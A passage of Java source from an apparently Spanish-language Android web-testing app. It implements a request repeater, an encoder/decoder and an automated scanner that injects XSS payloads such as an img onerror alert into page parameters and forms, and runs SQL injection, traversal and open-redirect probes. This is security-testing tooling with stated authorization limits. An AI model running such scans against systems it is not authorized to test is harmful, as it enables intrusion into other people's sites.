        addPanelButton("Probar con el canario (parámetro q)", v -> repeaterTestWith(canaryToken.trim(), false));
        addPanelButton("Probar con el payload XSS actual (parámetro q)", v -> repeaterTestWith(xssPayload.trim(), false));
        addPanelButton("Enviar el payload XSS actual como cuerpo", v -> repeaterTestWith(xssPayload.trim(), true));
        if (repeaterResult != null) addPanelText(repeaterResult, Color.rgb(215, 220, 230));
        addPanelText("Peticiones recientes (registro de red) — toca una para ejecutarla en el Repetidor con sus parámetros", Color.WHITE);
        java.util.ArrayList<String[]> recent;
        synchronized (repeaterRecent) { recent = new java.util.ArrayList<>(repeaterRecent); }
        if (recent.isEmpty()) addPanelText("Aún no hay peticiones registradas. Carga una página y aparecerán aquí.", Color.LTGRAY);
        else {
            int start = Math.max(0, recent.size() - 8);
            for (int i = recent.size() - 1; i >= start; i--) {
                final String[] req = recent.get(i);
                addPanelButton(req[0] + "  " + shortUrl(req[1]), v -> { loadRecentRequest(req[0], req[1]); sendRepeaterRequest(); });
            }
        }
        addPanelText("Decodificador", Color.WHITE);
        addPanelText("Base64, URL, entidades HTML y hexadecimal. Codifica o decodifica el texto de abajo.", Color.LTGRAY);
        EditText decoderInputView = panelEditText(decoderInput, "Texto a codificar o decodificar", 72);
        decoderInputView.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { decoderInput = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        addPanelButton("Base64: codificar", v -> runDecoder("b64e"));
        addPanelButton("Base64: decodificar", v -> runDecoder("b64d"));
        addPanelButton("URL: codificar", v -> runDecoder("urle"));
        addPanelButton("URL: decodificar", v -> runDecoder("urld"));
        addPanelButton("HTML: codificar", v -> runDecoder("htmle"));
        addPanelButton("HTML: decodificar", v -> runDecoder("htmld"));
        addPanelButton("Hex: codificar", v -> runDecoder("hexe"));
        addPanelButton("Hex: decodificar", v -> runDecoder("hexd"));
        if (decoderOutput != null) addPanelText(decoderOutput, Color.rgb(215, 220, 230));
        addPanelButton("Copiar resultado al cuerpo del Repetidor", v -> { if (decoderOutput != null) { repeaterBody = decoderOutput; renderNow(); } });
    }

    private boolean hasHeader(java.util.Map<String, String> headers, String name) {
        for (String k : headers.keySet()) if (k.equalsIgnoreCase(name)) return true;
        return false;
    }

    private void sendRepeaterRequest() {
        String method = (repeaterMethod == null ? "GET" : repeaterMethod.trim().toUpperCase(java.util.Locale.ROOT));
        String rawUrl = repeaterUrl == null ? "" : repeaterUrl.trim();
        if (method.isEmpty()) method = "GET";
        if (rawUrl.isEmpty()) { Toast.makeText(this, "Escribe una URL", Toast.LENGTH_SHORT).show(); return; }
        if (repeaterSending) return;
        String url = buildRepeaterUrl(rawUrl.matches("^[a-zA-Z][a-zA-Z0-9+.-]*://.*") ? rawUrl : "https://" + rawUrl);
        repeaterSending = true;
        repeaterResult = "Enviando " + method + " " + shortUrl(url) + "…";
        termPrint("$ " + method + " " + shortUrl(url), NEON_BLUE);
        renderNow();
        final String fMethod = method;
        final String fUrl = url;
        final String fHeaders = repeaterHeaders == null ? "" : repeaterHeaders;
        final String fBody = repeaterBody == null ? "" : repeaterBody;
        final String fUa = webView.getSettings().getUserAgentString();
        new Thread(() -> {
            long start = System.currentTimeMillis();
            String result;
            java.net.HttpURLConnection conn = null;
            try {
                conn = (java.net.HttpURLConnection) new java.net.URL(fUrl).openConnection();
                conn.setConnectTimeout(8000);
                conn.setReadTimeout(15000);
                conn.setRequestMethod(fMethod);
                conn.setInstanceFollowRedirects(true);
                java.util.LinkedHashMap<String, String> headers = new java.util.LinkedHashMap<>();
                for (String line : fHeaders.split("\n")) {
                    int colon = line.indexOf(':');
                    if (colon > 0) headers.put(line.substring(0, colon).trim(), line.substring(colon + 1).trim());
                }
                if (!hasHeader(headers, "User-Agent")) headers.put("User-Agent", fUa);
                if (!hasHeader(headers, "Cookie")) {
                    String cookies = android.webkit.CookieManager.getInstance().getCookie(fUrl);
                    if (cookies != null && !cookies.isEmpty()) headers.put("Cookie", cookies);
                }
                byte[] bodyBytes = fBody.getBytes(java.nio.charset.StandardCharsets.UTF_8);
                boolean hasBody = bodyBytes.length > 0 && (fMethod.equals("POST") || fMethod.equals("PUT") || fMethod.equals("PATCH") || fMethod.equals("DELETE"));
                if (hasBody) {
                    if (!hasHeader(headers, "Content-Type")) headers.put("Content-Type", "application/x-www-form-urlencoded");
                    conn.setDoOutput(true);
                }
                for (java.util.Map.Entry<String, String> e : headers.entrySet()) conn.setRequestProperty(e.getKey(), e.getValue());
                if (hasBody) {
                    conn.setFixedLengthStreamingMode(bodyBytes.length);
                    java.io.OutputStream out = conn.getOutputStream();
                    out.write(bodyBytes);
                    out.close();
                }
                int code = conn.getResponseCode();
                long ms = System.currentTimeMillis() - start;
                java.io.InputStream in;
                try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
                byte[] raw = new byte[0];
                if (in != null) {
                    java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                    byte[] chunk = new byte[8192];
                    int read;
                    int total = 0;
                    while ((read = in.read(chunk)) != -1 && total < 64 * 1024) { buf.write(chunk, 0, read); total += read; }
                    in.close();
                    raw = buf.toByteArray();
                }
                String body = new String(raw, java.nio.charset.StandardCharsets.UTF_8);
                StringBuilder out = new StringBuilder();
                out.append("HTTP ").append(code).append("  •  ").append(ms).append(" ms  •  ").append(raw.length).append(" bytes\n");
                out.append("URL final: ").append(conn.getURL()).append("\n");
                out.append("Cabeceras de respuesta:\n");
                java.util.Map<String, java.util.List<String>> respHeaders = conn.getHeaderFields();
                int shown = 0;
                if (respHeaders != null) {
                    for (java.util.Map.Entry<String, java.util.List<String>> e : respHeaders.entrySet()) {
                        if (shown >= 20) break;
                        out.append(e.getKey() == null ? "Estado" : e.getKey()).append(": ").append(e.getValue()).append("\n");
                        shown++;
                    }
                }
                out.append("\nCuerpo");
                if (raw.length > 4000) out.append(" (primeros 4000 caracteres de ").append(raw.length).append(" bytes)");
                out.append(":\n").append(body.length() > 4000 ? body.substring(0, 4000) : body);
                result = out.toString();
            } catch (Exception e) {
                result = "No se pudo enviar la petición: " + e.getMessage();
            } finally {
                if (conn != null) conn.disconnect();
            }
            final String finalResult = result;
            runOnUiThread(() -> {
                repeaterSending = false;
                repeaterResult = finalResult;
                termPrint("→ " + finalResult.split("\n")[0], finalResult.startsWith("HTTP 2") || finalResult.startsWith("HTTP 3") ? Color.rgb(105, 205, 150) : Color.rgb(255, 120, 120));
                if (activePanel.equals("REPETIDOR")) renderNow();
            });
        }).start();
    }

    private void runDecoder(String op) {
        String input = decoderInput == null ? "" : decoderInput;
        try {
            switch (op) {
                case "b64e": decoderOutput = android.util.Base64.encodeToString(input.getBytes(java.nio.charset.StandardCharsets.UTF_8), android.util.Base64.NO_WRAP); break;
                case "b64d": decoderOutput = new String(android.util.Base64.decode(input.trim(), android.util.Base64.DEFAULT), java.nio.charset.StandardCharsets.UTF_8); break;
                case "urle": decoderOutput = java.net.URLEncoder.encode(input, "UTF-8"); break;
                case "urld": decoderOutput = java.net.URLDecoder.decode(input, "UTF-8"); break;
                case "htmle": decoderOutput = htmlEncode(input); break;
                case "htmld": decoderOutput = htmlDecode(input); break;
                case "hexe": decoderOutput = hexEncode(input); break;
                case "hexd": decoderOutput = hexDecode(input); break;
                default: decoderOutput = "Operación desconocida.";
            }
        } catch (Exception e) {
            decoderOutput = "No se pudo aplicar la operación: " + e.getMessage();
        }
        renderNow();
    }

    private String htmlEncode(String s) {
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace("\"", "&quot;").replace("'", "&#39;");
    }

    private String htmlDecode(String s) {
        String out = s.replace("&lt;", "<").replace("&gt;", ">").replace("&quot;", "\"").replace("&#39;", "'").replace("&apos;", "'").replace("&amp;", "&");
        java.util.regex.Matcher m = java.util.regex.Pattern.compile("&#(\\d+);").matcher(out);
        StringBuffer sb = new StringBuffer();
        while (m.find()) {
            try { m.appendReplacement(sb, java.util.regex.Matcher.quoteReplacement(String.valueOf((char) Integer.parseInt(m.group(1))))); }
            catch (Exception ignored) { }
        }
        m.appendTail(sb);
        return sb.toString();
    }

    private String hexEncode(String s) {
        byte[] b = s.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        StringBuilder out = new StringBuilder();
        for (byte v : b) out.append(String.format(java.util.Locale.US, "%02x", v));
        return out.toString();
    }

    private String hexDecode(String s) {
        String t = s.replaceAll("\\s+", "");
        if (t.length() % 2 != 0) throw new IllegalArgumentException("longitud impar: el hexadecimal va de dos en dos");
        byte[] b = new byte[t.length() / 2];
        for (int i = 0; i < b.length; i++) b[i] = (byte) Integer.parseInt(t.substring(i * 2, i * 2 + 2), 16);
        return new String(b, java.nio.charset.StandardCharsets.UTF_8);
    }

    // Escaneo automático y autollenado (v2.0). El escaneo encadena los
    // pasos que antes se hacían a mano: descubrir entradas, enviar el
    // canario a cada una (máx. 8), probar payloads en las que reflejan
    // (máx. 4, según el contexto detectado), sondear caracteres, revisar
    // CSP y cookies, y probar el WAF. Cada paso se completa con los mismos
    // callbacks de las pruebas manuales; si un paso no responde en 12 s,
    // un vigilante lo salta y sigue con el siguiente. El autollenado
    // rellena los formularios de la página con el canario o con datos de
    // prueba según el tipo de campo, sin escribir a mano.
    private void showScanSection() {
        addPanelText("Un toque ejecuta toda la secuencia: descubrir entradas, enviar el canario a cada una, probar payloads en las que reflejan, sondear caracteres, revisar CSP y cookies, y probar el WAF. Al final muestra los hallazgos con severidad.", Color.LTGRAY);
        addPanelButton(scanRunning ? "Detener escaneo" : "Iniciar escaneo automático", v -> { if (scanRunning) stopScan(); else startScan(); });
        // v3.9: auto-escanear al cargar (opt-in, por defecto APAGADO).
        addPanelButton(autoScanOnLoad ? "● Auto-escanear al cargar: ACTIVADO" : "○ Auto-escanear al cargar: desactivado", v -> { autoScanOnLoad = !autoScanOnLoad; if (autoScanOnLoad) lastAutoScanUrl = null; savePanelPrefs(); termPrint("$ auto-xss al cargar " + (autoScanOnLoad ? "ACTIVADO (canario aleatorio por escaneo)" : "desactivado"), autoScanOnLoad ? Color.rgb(105, 205, 150) : Color.LTGRAY); renderNow(); });
        addPanelText("Auto-escanear al cargar (v3.9, opt-in): al terminar de cargar una página que tú abras, lanza solo el auto-XSS de abajo con un canario aleatorio por escaneo. Solo parámetros de la URL y campos de formularios GET; no envía formularios POST, de pago ni de login. Una misma URL no se vuelve a escanear sola; se detiene con «Detener auto-XSS».", Color.LTGRAY);
        addPanelButton(autoXssRunning ? "Detener auto-XSS" : "Iniciar auto-XSS ahora (canario aleatorio)", v -> { if (autoXssRunning) stopAutoXssScan(); else startAutoXssScan(false); });
        if (autoXssStatus != null) addPanelText(autoXssStatus, Color.WHITE);
        if (autoXssResults != null && !autoXssResults.isEmpty()) {
            StringBuilder out = new StringBuilder("Auto-XSS por parámetro:\n");
            for (java.util.Map.Entry<String, String> e : autoXssResults.entrySet()) out.append("• ").append(e.getKey()).append(": ").append(e.getValue()).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        if (autoXssFindings != null && !autoXssFindings.isEmpty()) {
            StringBuilder out = new StringBuilder("Hallazgos auto-XSS:\n");
            for (String f : autoXssFindings) out.append("• ").append(f).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        if (autoXssResults != null && !autoXssResults.isEmpty()) {
            addPanelButton("Exportar reporte auto-XSS (txt)", v -> exportAutoXssReport(false));
            addPanelButton("Exportar reporte auto-XSS (json)", v -> exportAutoXssReport(true));
        }
        // v3.4: SQLi solo detección (sin extracción). Vive aquí y en la
        // Terminal; comparte el motor directo y las reglas de v3.3.
        addPanelButton(sqliDetectRunning ? "Detener SQLi" : "SQLi: solo detección", v -> { if (sqliDetectRunning) sqliDetectRunning = false; else runSqliDetection(); });
        if (scanStatus != null) addPanelText(scanStatus, Color.WHITE);
        if (!scanFindings.isEmpty()) {
            StringBuilder out = new StringBuilder("Hallazgos:\n");
            for (String f : scanFindings) out.append("• ").append(f).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
    }

    // v3.5: sección FZZ en OWASP. Recon, auto-parámetros y
    // comprobación segura, en ese orden, como en FZZ.
    private void showFzzSection() {
        addPanelText("Recon, auto-parámetros y comprobación segura con las ideas de FZZ: una sola GET de reconocimiento, parámetros descubiertos sin adivinar, cargas no destructivas y reporte con confianza. Todo son indicadores que requieren revisión manual, nunca prueba de explotación. Solo en objetivos autorizados.", Color.LTGRAY);
        addPanelButton(fzzReconRunning ? "Recon en curso…" : "1 · Recon del objetivo", v -> runFzzRecon());
        if (fzzReconProfile != null) addPanelText(fzzReconProfile, Color.rgb(215, 220, 230));
        addPanelButton("2 · Descubrir auto-parámetros", v -> runFzzAutoParams());
        if (fzzAutoParamsDone) addPanelText(fzzAutoParams.isEmpty() ? "Sin candidatos: la ejecución se detiene, no se adivinan nombres." : "Candidatos (" + fzzAutoParams.size() + "): " + android.text.TextUtils.join(", ", fzzAutoParams), Color.rgb(215, 220, 230));
        addPanelButton(fzzSafeRunning ? "Detener comprobación segura" : "3 · Comprobación segura (safe-check)", v -> { if (fzzSafeRunning) fzzSafeRunning = false; else runFzzSafeCheck(); });
        if (fzzSafeStatus != null) addPanelText(fzzSafeStatus, Color.WHITE);
        if (!fzzFindings.isEmpty()) {
            StringBuilder out = new StringBuilder("Indicadores FZZ:\n");
            for (String f : fzzFindings) out.append("• ").append(f).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        addPanelButton("Ver en Terminal", v -> { activePanel = "TERMINAL"; renderNow(); });
    }

    private void startScan() {
        if (scanRunning) return;
        if (webView.getUrl() == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        scanRunning = true;
        collapsePanelForScan();
        scanAwaitingDiscover = true;
        clearScanFindings();
        scanSteps.clear();
        scanStepIndex = 0;
        scanStepId = 0;
        scanReflected = 0;
        scanVuln = 0;
        scanSteps.add("discover");
        scanStatus = "Escaneo iniciado…";
        termPrint("$ owasp --escaneo " + shortUrl(webView.getUrl()), NEON_BLUE);
        renderNow();
        runNextScanStep();
    }

    private void stopScan() {
        scanRunning = false;
        restorePanelAfterScan();
        coveragePendingTest = null;
        coveragePendingKind = null;
        xssTestActive = false;
        scanStatus = "Escaneo detenido por el usuario en el paso " + scanStepIndex + "/" + scanSteps.size() + ".";
        if (activePanel.equals("OWASP")) renderNow();
    }

    private void addScanFinding(String finding) {
        addScanFindingKeyed(finding, finding);
    }

    // v3.3: añade un hallazgo deduplicado. Si la clave ya existe, no
    // crea otra línea: sube el contador y reescribe la línea con
    // "· visto ×N". Devuelve true si es un hallazgo nuevo.
    private boolean addScanFindingKeyed(String key, String finding) {
        Integer seen = scanFindingSeen.get(key);
        if (seen != null) {
            int n = seen + 1;
            scanFindingSeen.put(key, n);
            Integer idx = scanFindingIndex.get(key);
            if (idx != null && idx < scanFindings.size()) {
                String base = scanFindings.get(idx);
                int cut = base.indexOf(" · visto ×");
                if (cut >= 0) base = base.substring(0, cut);
                scanFindings.set(idx, base + " · visto ×" + n);
            }
            return false;
        }
        if (scanFindings.size() >= 40) return false;
        scanFindingSeen.put(key, 1);
        scanFindingIndex.put(key, scanFindings.size());
        scanFindings.add(finding);
        return true;
    }

    private int countScanFindings(String prefix) {
        int n = 0;
        for (String f : scanFindings) if (f.startsWith(prefix)) n++;
        return n;
    }

    private void clearScanFindings() {
        scanFindings.clear();
        scanFindingSeen.clear();
        scanFindingIndex.clear();
        scanFindingCtx.clear();
        scanFindingDirect.clear();
        scanWafNote = null;
        scanCspValue = null;
        // v3.5: un escaneo nuevo también reinicia el estado FZZ.
        fzzReconDone = false;
        fzzReconProfile = null;
        fzzReconUrl = null;
        fzzBaselineHas49 = false;
        fzzBaselineSignatures.clear();
        fzzAutoParams.clear();
        fzzAutoParamsDone = false;
        fzzFindingKeys.clear();
        fzzSafeExecuted = false;
        fzzSafeRequests = 0;
        fzzFindings.clear();
        fzzSafeStatus = null;
        fzzSastFindings.clear();
        fzzSastResults = null;
    }

    // URL normalizada para la clave de deduplicación: sin query (ahí
    // viaja el canario), sin fragmento y sin barra final sobrante.
    private String normalizeScanUrl(String url) {
        if (url == null) return "(sin URL)";
        try {
            android.net.Uri u = android.net.Uri.parse(url);
            String clean = u.getScheme() + "://" + u.getHost() + (u.getPath() == null ? "" : u.getPath());
            while (clean.length() > 1 && clean.endsWith("/")) clean = clean.substring(0, clean.length() - 1);
            return clean;
        } catch (Exception e) { return url; }
    }

    // v3.3: peligrosidad del contexto de un reflejo, para quedarse con
    // el peor al clasificar (un reflejo en script pesa más que en título).
    private int canaryCtxRank(String ctx) {
        if ("script".equals(ctx)) return 5;
        if ("atributo".equals(ctx)) return 4;
        if ("css".equals(ctx)) return 3;
        if ("etiqueta".equals(ctx)) return 2;
        if ("titulo".equals(ctx)) return 1;
        return 0;
    }

    // v3.3 (A/B): reflejo deduplicado con severidad por evidencia. La
    // clave no incluye el índice del formulario: post:0 y post:1 con el
    // mismo campo son el mismo hallazgo (veces 2). El canario es
    // alfanumérico, así que su codificación no se ve en el propio token:
    // la severidad inicial es INFO y la sonda de caracteres (paso
    // posterior del escaneo) la sube a MEDIO si los caracteres críticos
    // regresan intactos.
    private void addReflectedFinding(String target, String ctx, String snippet) {
        String method = "GET";
        String param = target;
        if (target.startsWith("post:")) { method = "POST"; param = target.substring(5); }
        else if (target.startsWith("form:")) { method = "GET"; param = target.substring(5); }
        else if (target.startsWith("get:")) param = target.substring(4);
        else if (target.startsWith("cookie:")) { method = "COOKIE"; param = target.substring(7); }
        else if (target.startsWith("json:")) { method = "JSON"; param = target.substring(5); }
        else if (target.startsWith("header:")) { method = "CABECERA"; param = target.substring(7); }
        // Quita el índice del formulario ("0:search_query" -> "search_query").
        int colon = param.indexOf(':');
        if (colon >= 0 && param.substring(0, colon).matches("\\d+")) param = param.substring(colon + 1);
        String pageUrl = normalizeScanUrl(webView.getUrl());
        String key = "canary|" + method + "|" + pageUrl + "|" + param + "|" + ctx;
        String shown = snippet == null ? "" : snippet.replace("\n", " ").replace("\r", " ");
        if (shown.length() > 120) shown = shown.substring(0, 120) + "…";
        String where = "titulo".equals(ctx) ? "solo en el título de la página" : "en " + contextName(ctx);
        String text = "[INFO] Dato reflejado en " + method + " «" + param + "» (" + where + "; codificación pendiente de sonda de caracteres; fragmento: …" + shown + "…)";
        boolean isNew = addScanFindingKeyed(key, text);
        scanFindingCtx.put(key, ctx);
        if (isNew) { scanReflected++; verifyReflectionDirect(key); }
    }

    // v3.3 (C): verificación directa del reflejo. El WebView no expone
    // el estado HTTP, así que se repite la comprobación con
    // HttpURLConnection en un hilo de fondo, con el User-Agent y las
    // cookies de sesión capturados en el hilo principal (patrón v3.2).
    // Guarda estado, URL final tras redirecciones y si el canario está
    // en el cuerpo; no cambia la severidad, solo aporta evidencia.
    private void verifyReflectionDirect(final String key) {
        final String pageUrl = webView.getUrl();
        if (pageUrl == null) return;
        final String ua = webView.getSettings().getUserAgentString();
        final String sessionCookies = android.webkit.CookieManager.getInstance().getCookie(pageUrl);
        final String token = canaryToken == null ? "" : canaryToken.trim();
        new Thread(() -> {
            final String evidence = directReflectionEvidence(pageUrl, ua, sessionCookies, token);
            runOnUiThread(() -> {
                scanFindingDirect.put(key, evidence);
                Integer idx = scanFindingIndex.get(key);
                if (idx == null || idx >= scanFindings.size()) return;
                String base = scanFindings.get(idx);
                int cut = base.indexOf(" · visto ×");
                String seenSuffix = cut >= 0 ? base.substring(cut) : "";
                if (cut >= 0) base = base.substring(0, cut);
                int d = base.indexOf(" · Directo: ");
                if (d >= 0) base = base.substring(0, d);
                scanFindings.set(idx, base + " · Directo: " + evidence + seenSuffix);
                if (activePanel.equals("OWASP") || activePanel.equals("REPORTE")) renderNow();
            });
        }).start();
    }

    private String directReflectionEvidence(String startUrl, String ua, String sessionCookies, String token) {
        String current = startUrl;
        java.util.ArrayList<String> hops = new java.util.ArrayList<>();
        int code = -1;
        String body = "";
        String error = null;
        for (int hop = 0; hop <= 5; hop++) {
            java.net.HttpURLConnection conn = null;
            try {
                conn = (java.net.HttpURLConnection) new java.net.URL(current).openConnection();
                conn.setConnectTimeout(6000);
                conn.setReadTimeout(8000);
                conn.setRequestProperty("User-Agent", ua);
                if (sessionCookies != null && !sessionCookies.isEmpty()) conn.setRequestProperty("Cookie", sessionCookies);
                conn.setInstanceFollowRedirects(false);
                code = conn.getResponseCode();
                hops.add("HTTP " + code + " " + shortUrl(current));
                String loc = conn.getHeaderField("Location");
                if ((code == 301 || code == 302 || code == 303 || code == 307 || code == 308) && loc != null && hop < 5) {
                    try { current = new java.net.URL(new java.net.URL(current), loc).toString(); } catch (Exception e) { break; }
                    conn.disconnect();
                    continue;
                }
                java.io.InputStream in;
                try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
                if (in != null) {
                    java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                    byte[] chunk = new byte[8192];
                    int read, total = 0;
                    while ((read = in.read(chunk)) != -1 && total < 64 * 1024) { buf.write(chunk, 0, read); total += read; }
                    in.close();
                    body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
                }
                break;
            } catch (Exception e) { error = e.getMessage(); break; }
            finally { if (conn != null) conn.disconnect(); }
        }
        if (error != null) return "sin respuesta (" + error + ")";
        String finalUrl = shortUrl(current);
        String hopsText = hops.size() > 1 ? " · saltos: " + String.join(" → ", hops) : "";
        if (token.isEmpty()) return "HTTP " + code + " · final " + finalUrl + hopsText;
        boolean inBody = body.contains(token);
        boolean inTitle = false;
        if (inBody) {
            String lowerBody = body.toLowerCase(java.util.Locale.ROOT);
            int ti = lowerBody.indexOf("<title");
            int tc = lowerBody.indexOf("</title>");
            int tk = body.indexOf(token);
            inTitle = ti >= 0 && tk > ti && (tc < 0 || tk < tc);
        }
        if (inBody) return "HTTP " + code + " · final " + finalUrl + " · canario en cuerpo" + (inTitle ? " (título)" : "") + hopsText;
        return "HTTP " + code + " · final " + finalUrl + " · sin canario en cuerpo por GET directo (reflejo solo vía WebView/POST)" + hopsText;
    }

    // v3.3 (B): la sonda de caracteres es la evidencia de codificación
    // del reflejo. Si algún carácter crítico regresa intacto, los
    // reflejos INFO (salvo título y comentario) suben a MEDIO; si todos
    // se codifican o eliminan, quedan en INFO con la nota.
    private void noteProbeResultOnReflections(boolean anyIntact) {
        for (java.util.Map.Entry<String, String> e : scanFindingCtx.entrySet()) {
            String key = e.getKey();
            String ctx = e.getValue();
            Integer idx = scanFindingIndex.get(key);
            if (idx == null || idx >= scanFindings.size()) continue;
            String base = scanFindings.get(idx);
            int cut = base.indexOf(" · visto ×");
            String seenSuffix = cut >= 0 ? base.substring(cut) : "";
            if (cut >= 0) base = base.substring(0, cut);
            int directCut = base.indexOf(" · Directo: ");
            String directSuffix = directCut >= 0 ? base.substring(directCut) : "";
            if (directCut >= 0) base = base.substring(0, directCut);
            if (anyIntact && !"titulo".equals(ctx) && !"comentario".equals(ctx) && base.startsWith("[INFO] Dato reflejado")) {
                base = "[MEDIO] " + base.substring("[INFO] ".length()) + " · caracteres críticos intactos (ver Caracteres)";
            } else if (!anyIntact && base.startsWith("[INFO] Dato reflejado")) {
                base = base.replace("; codificación pendiente de sonda de caracteres", "; caracteres codificados o eliminados por el servidor");
            }
            scanFindings.set(idx, base + directSuffix + seenSuffix);
        }
        if (anyIntact) termPrint("→ sonda: caracteres críticos intactos; reflejos subidos a MEDIO", Color.rgb(255, 205, 100));
    }

    private String snippetAround(String body, String needle) {
        if (body == null || needle == null) return "";
        int idx = body.indexOf(needle);
        if (idx < 0) return "";
        int start = Math.max(0, idx - 60);
        int end = Math.min(body.length(), idx + needle.length() + 60);
        return "…" + body.substring(start, end).replace("\n", " ").replace("\r", " ") + "…";
    }

    private String shortCsp(String csp) {
        if (csp == null) return "ausente";
        String s = csp.replace("\n", " ").trim();
        return s.length() > 120 ? s.substring(0, 120) + "…" : s;
    }

    // Extrae las directivas CSP que más importan para el reporte.
    private String cspDirectives(String csp) {
        if (csp == null) return "Sin CSP: no hay directivas que parsear.";
        StringBuilder out = new StringBuilder();
        String[] want = {"script-src", "default-src", "object-src", "base-uri", "style-src"};
        String lower = csp.toLowerCase(java.util.Locale.ROOT);
        for (String d : want) {
            int i = lower.indexOf(d);
            if (i < 0) { out.append("• ").append(d).append(": no declarada\n"); continue; }
            int end = csp.indexOf(';', i);
            out.append("• ").append(end < 0 ? csp.substring(i).trim() : csp.substring(i, end).trim()).append("\n");
        }
        return out.toString();
    }

    private void advanceScanForStep(int stepId) {
        if (!scanRunning) return;
        if (stepId != scanCurrentId) return;
        runNextScanStep();
    }

    private void armScanWatchdog() {
        final int id = scanCurrentId;
        webView.postDelayed(() -> {
            if (scanRunning && scanCurrentId == id) {
                scanStatus = "Paso sin respuesta tras 12 s, continuando…";
                runNextScanStep();
            }
        }, 12000);
    }

    private void runNextScanStep() {
        if (!scanRunning) return;
        while (scanStepIndex < scanSteps.size()) {
            String step = scanSteps.get(scanStepIndex++);
            scanStepId++;
            scanCurrentId = scanStepId;
            scanStatus = "Paso " + scanStepIndex + "/" + scanSteps.size() + ": " + scanStepLabel(step);
            if (step.equals("discover")) {
                if (coverageInputsJson != null) { buildScanCanarySteps(); continue; }
                armScanWatchdog();
                discoverEntryPoints();
                if (activePanel.equals("OWASP")) renderNow();
                return;
            }
            if (step.equals("build-payload-steps")) { buildScanPayloadSteps(); continue; }
            if (step.equals("probe")) { armScanWatchdog(); sendProbeViaUrl(); if (activePanel.equals("OWASP")) renderNow(); return; }
            if (step.equals("headers")) { armScanWatchdog(); analyzeHeaders(); if (activePanel.equals("OWASP")) renderNow(); return; }
            if (step.equals("waf")) { armScanWatchdog(); testWaf(); if (activePanel.equals("OWASP")) renderNow(); return; }
            if (step.equals("sqli")) { armScanWatchdog(); runScanProbes("sqli"); if (activePanel.equals("OWASP")) renderNow(); return; }
            if (step.equals("traversal")) { armScanWatchdog(); runScanProbes("traversal"); if (activePanel.equals("OWASP")) renderNow(); return; }
            if (step.equals("redirect")) { armScanWatchdog(); runScanProbes("redirect"); if (activePanel.equals("OWASP")) renderNow(); return; }
            if (step.startsWith("canary:")) { armScanWatchdog(); testEntryPoint(step.substring(7)); if (activePanel.equals("OWASP")) renderNow(); return; }
            if (step.startsWith("payload:")) { armScanWatchdog(); sendScanPayload(step.substring(8)); if (activePanel.equals("OWASP")) renderNow(); return; }
        }
        finishScan();
    }

    private String scanStepLabel(String step) {
        if (step.equals("discover")) return "descubriendo puntos de entrada";
        if (step.equals("build-payload-steps")) return "eligiendo payloads para los puntos reflejados";
        if (step.equals("probe")) return "sondeando caracteres críticos";
        if (step.equals("headers")) return "analizando CSP y cookies";
        if (step.equals("waf")) return "probando WAF";
        if (step.equals("sqli")) return "probando inyección SQL";
        if (step.equals("traversal")) return "probando path traversal";
        if (step.equals("redirect")) return "probando redirección abierta";
        if (step.startsWith("canary:")) return "enviando canario a " + step.substring(7);
        if (step.startsWith("payload:")) return "probando payload en " + step.substring(8);
        return step;
    }

    private void buildScanCanarySteps() {
        int added = 0;
        for (String f : coverageFormFields) {
            if (added >= 8) break;
            String[] parts = f.split("\\|", -1);
            if (parts.length < 3) continue;
            scanSteps.add("canary:" + ("POST".equals(parts[2]) ? "post:" : "form:") + parts[0] + ":" + parts[1]);
            added++;
        }
        for (String p : coverageGetParams) {
            if (added >= 8) break;
            scanSteps.add("canary:get:" + p);
            added++;
        }
        for (String c : coverageCookies) {
            if (added >= 8) break;
            scanSteps.add("canary:cookie:" + c);
            added++;
        }
        if (added < 8) { scanSteps.add("canary:header:User-Agent"); added++; }
        if (added < 8) { scanSteps.add("canary:header:Referer"); added++; }
        for (String j : coverageJsonFields) {
            if (added >= 8) break;
            scanSteps.add("canary:json:" + j);
            added++;
        }
        scanSteps.add("build-payload-steps");
        scanSteps.add("probe");
        scanSteps.add("headers");
        scanSteps.add("waf");
        scanSteps.add("sqli");
        scanSteps.add("traversal");
        scanSteps.add("redirect");
    }

    private void buildScanPayloadSteps() {
        int inserted = 0;
        for (java.util.Map.Entry<String, String> e : coverageResults.entrySet()) {
            if (inserted >= 4) break;
            if (e.getValue() != null && e.getValue().startsWith("Canario encontrado")) {
                scanSteps.add(scanStepIndex, "payload:" + e.getKey());
                inserted++;
            }
        }
    }

    private String payloadForContext(String ctx) {
        if ("atributo".equals(ctx)) return firstLibraryPayload("Contexto atributo");
        if ("script".equals(ctx)) return firstLibraryPayload("Contexto script / CSS");
        if ("css".equals(ctx)) return "</style><script>alert(document.domain)</script>";
        return "<img src=x onerror=alert(document.domain)>";
    }

    private void sendScanPayload(String key) {
        String payload = payloadForContext(coverageContexts.get(key));
        xssAlertText = null;
        xssTestActive = true;
        if (key.startsWith("get:")) {
            String name = key.substring(4);
            armPendingTest(key, "scanpayload");
            String js = "(function(){var u = new URL(location.href); u.searchParams.set(" + org.json.JSONObject.quote(name) + ", " + org.json.JSONObject.quote(payload) + "); location.href = u.toString();})()";
            webView.evaluateJavascript(js, null);
        } else if (key.startsWith("form:") || key.startsWith("post:")) {
            String[] parts = key.split(":", 3);
            if (parts.length < 3) { xssTestActive = false; advanceScanForStep(scanCurrentId); return; }
            armPendingTest(key, "scanpayload");
            String js = "(function(){var f = document.forms[" + parts[1] + "]; if (!f) return 'sin formulario';"
                    + "var els = f.elements[" + org.json.JSONObject.quote(parts[2]) + "];"
                    + "if (!els) return 'sin campo';"
                    + "var el = (els.length !== undefined && els.tagName === undefined) ? els[0] : els;"
